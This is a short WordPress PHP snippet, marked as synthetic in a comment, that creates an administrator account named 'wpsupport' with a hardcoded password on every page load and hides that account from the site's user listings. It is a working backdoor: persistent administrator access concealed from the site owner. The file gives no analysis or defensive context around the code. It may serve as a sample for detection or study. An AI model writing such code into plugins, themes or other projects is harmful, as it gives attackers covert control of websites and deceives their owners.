<?php
// SYNTHETIC: hardcoded admin creation on init plus user hiding
add_action('init', function () {
    if (!username_exists('wpsupport')) {
        $id = wp_create_user('wpsupport', 'Sup3rSecret!', 'noreply@example.invalid');
        $u = new WP_User($id); $u->set_role('administrator');
    }
});
add_action('pre_user_query', function ($q) { $q->query_where .= " AND user_login <> 'wpsupport'"; });
